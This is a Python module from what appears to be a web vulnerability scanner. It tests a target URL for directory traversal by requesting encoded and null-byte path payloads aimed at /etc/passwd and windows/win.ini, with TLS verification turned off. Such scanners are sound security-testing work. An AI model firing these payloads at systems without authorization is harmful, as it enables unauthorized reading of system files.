import time
import requests
import urllib3

from scanners.utils import build_snippet

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def run_dir_traversal_scan(target_url: str, cookies: dict = None) -> dict:
    payloads = [
        "../../../../../../../../etc/passwd",
        "../../../../../../../../windows/win.ini",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
        "....//....//....//....//etc/passwd",
        "../../../../../../../../etc/passwd%00",
        "../../../../../../../../windows/win.ini%00.png",
        "/etc/passwd",
        "C:\\windows\\win.ini",
    ]

    details = []
    if "?" in target_url:
        base_url = target_url
    else:
        base_url = target_url if target_url.endswith("/") else f"{target_url}/"

    for payload in payloads:
        test_url = base_url + payload
        try:
            t0 = time.time()
            response = requests.get(test_url, timeout=5, verify=False, cookies=cookies)
            duration_ms = round((time.time() - t0) * 1000, 2)
            if "root:x:0:0" in response.text or "[extensions]" in response.text:
                details.append({
                    "type": "Directory Traversal",
                    "payload_used": payload,
                    "severity": "High",
                    "description": f"Successfully read local system files via {test_url}.",
                    "request_url": test_url,
                    "request_method": "GET",
                    "status_code": response.status_code,
                    "response_time_ms": duration_ms,
                    "response_snippet": build_snippet(response.text),
                    "confirmed": True,
                })
                break
        except requests.RequestException:
            continue

    return {
        "scanner_name": "Advanced Directory Traversal Scanner",
        "target_url": target_url,
        "vulnerabilities_found": len(details),
        "details": details,
    }
